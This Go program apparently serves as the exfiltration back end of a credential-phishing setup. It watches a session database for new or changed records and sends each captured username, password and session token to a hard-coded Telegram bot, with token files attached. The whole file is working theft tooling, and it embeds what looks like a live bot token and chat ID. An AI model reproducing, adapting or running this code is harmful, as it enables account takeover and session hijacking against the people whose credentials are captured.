package main

import (
	"bufio"
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"mime/multipart"
	"net/http"
	"os"
	"path/filepath"
	"regexp"
	"strings"

	"github.com/fsnotify/fsnotify"
)

var sessionRegex = regexp.MustCompile(`sessions:(\d+)`)

var userCache = make(map[string]map[string]interface{})
var messageIDs = make(map[string]int)

const BOT_TOKEN = "8471535230:AAFtKZ2V4zkcCW6yTHs1rGrdb9waaiDQzIQ"
const CHAT_ID = "7600034451"
const TOKEN_DIR = "./tokens"

func ensureTokenDir() {
	if _, err := os.Stat(TOKEN_DIR); os.IsNotExist(err) {
		os.MkdirAll(TOKEN_DIR, 0755)
	}
}

func saveToken(username string, token string) string {
	ensureTokenDir()
	filename := filepath.Join(TOKEN_DIR, username+".json")
	data := map[string]string{
		"username": username,
		"token":    token,
	}
	bytes, _ := json.MarshalIndent(data, "", "  ")
	os.WriteFile(filename, bytes, 0644)
	return filename
}

// Send a Telegram message with a file attachment
func sendMessageWithFile(text, filePath string) (int, error) {
	body := &bytes.Buffer{}
	writer := multipart.NewWriter(body)

	writer.WriteField("chat_id", CHAT_ID)
	writer.WriteField("caption", text)

	file, err := os.Open(filePath)
	if err != nil {
		return 0, err
	}
	defer file.Close()

	part, err := writer.CreateFormFile("document", filepath.Base(filePath))
	if err != nil {
		return 0, err
	}
	io.Copy(part, file)
	writer.Close()

	resp, err := http.Post(fmt.Sprintf("https://api.telegram.org/bot%s/sendDocument", BOT_TOKEN), writer.FormDataContentType(), body)
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()

	var res map[string]interface{}
	json.NewDecoder(resp.Body).Decode(&res)
	if ok, _ := res["ok"].(bool); ok {
		result := res["result"].(map[string]interface{})
		return int(result["message_id"].(float64)), nil
	}
	return 0, fmt.Errorf("failed to send document")
}

// Compare safely
func compareValues(a, b interface{}) bool {
	aj, _ := json.Marshal(a)
	bj, _ := json.Marshal(b)
	return string(aj) == string(bj)
}

func scanSessions(filePath string, initial bool) {
	file, err := os.Open(filePath)
	if err != nil {
		fmt.Println("Read error:", err)
		return
	}
	defer file.Close()

	scanner := bufio.NewScanner(file)
	var lastSession string

	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())

		if strings.Contains(line, "sessions:") {
			match := sessionRegex.FindStringSubmatch(line)
			if len(match) == 2 {
				lastSession = match[1]
			}
			continue
		}

		if strings.HasPrefix(line, "{") && lastSession != "" {
			var data map[string]interface{}
			if err := json.Unmarshal([]byte(line), &data); err != nil {
				lastSession = ""
				continue
			}

			username, ok := data["username"].(string)
			if !ok || username == "" || username == "unknown" {
				lastSession = ""
				continue
			}

			password, _ := data["password"].(string)
			token, _ := data["token"].(string)

			oldData, exists := userCache[username]

			if !exists {
				// Cache silently on initial scan
				userCache[username] = data
				if !initial {
					// Save token file if exists
					filePath := ""
					if token != "" {
						filePath = saveToken(username, token)
					}
					msgText := fmt.Sprintf("🆕 NEW USER SESSION:\nUsername: %s\nPassword: %s", username, password)
					msgID, err := sendMessageWithFile(msgText, filePath)
					if err == nil {
						messageIDs[username] = msgID
					}
				}
			} else {
				// Detect changes
				changes := make(map[string]interface{})
				for k, v := range data {
					oldVal, ok := oldData[k]
					if !ok || !compareValues(oldVal, v) {
						changes[k] = v
					}
				}

				if len(changes) > 0 {
					userCache[username] = data
					// Update token file if token changed
					filePath := ""
					if newToken, ok := changes["token"].(string); ok && newToken != "" {
						filePath = saveToken(username, newToken)
					}
					msgText := fmt.Sprintf("♻️ USER UPDATED:\nUsername: %s\nCHANGES: %v", username, changes)

					if msgID, ok := messageIDs[username]; ok {
						// Telegram doesn't allow editing file attachments, so we can delete + resend if needed
						// For simplicity, just send new document message
						newMsgID, err := sendMessageWithFile(msgText, filePath)
						if err == nil {
							messageIDs[username] = newMsgID
						}
					} else {
						newMsgID, err := sendMessageWithFile(msgText, filePath)
						if err == nil {
							messageIDs[username] = newMsgID
						}
					}
				}
			}

			lastSession = ""
		}
	}
}

func main() {
	filePath := "/root/.test/data.db"

	if _, err := os.Stat(filePath); err != nil {
		log.Fatal("File not found:", filePath)
	}

	watcher, err := fsnotify.NewWatcher()
	if err != nil {
		log.Fatal(err)
	}
	defer watcher.Close()

	// Silent initial scan
	scanSessions(filePath, true)

	err = watcher.Add(filePath)
	if err != nil {
		log.Fatal(err)
	}

	fmt.Println("🔍 Monitoring for NEW or UPDATED sessions (Telegram alerts with token file)")

	done := make(chan bool)
	go func() {
		for {
			select {
			case event := <-watcher.Events:
				if event.Op&fsnotify.Write == fsnotify.Write {
					scanSessions(filePath, false)
				}
			case err := <-watcher.Errors:
				fmt.Println("Watcher error:", err)
			}
		}
	}()

	<-done
}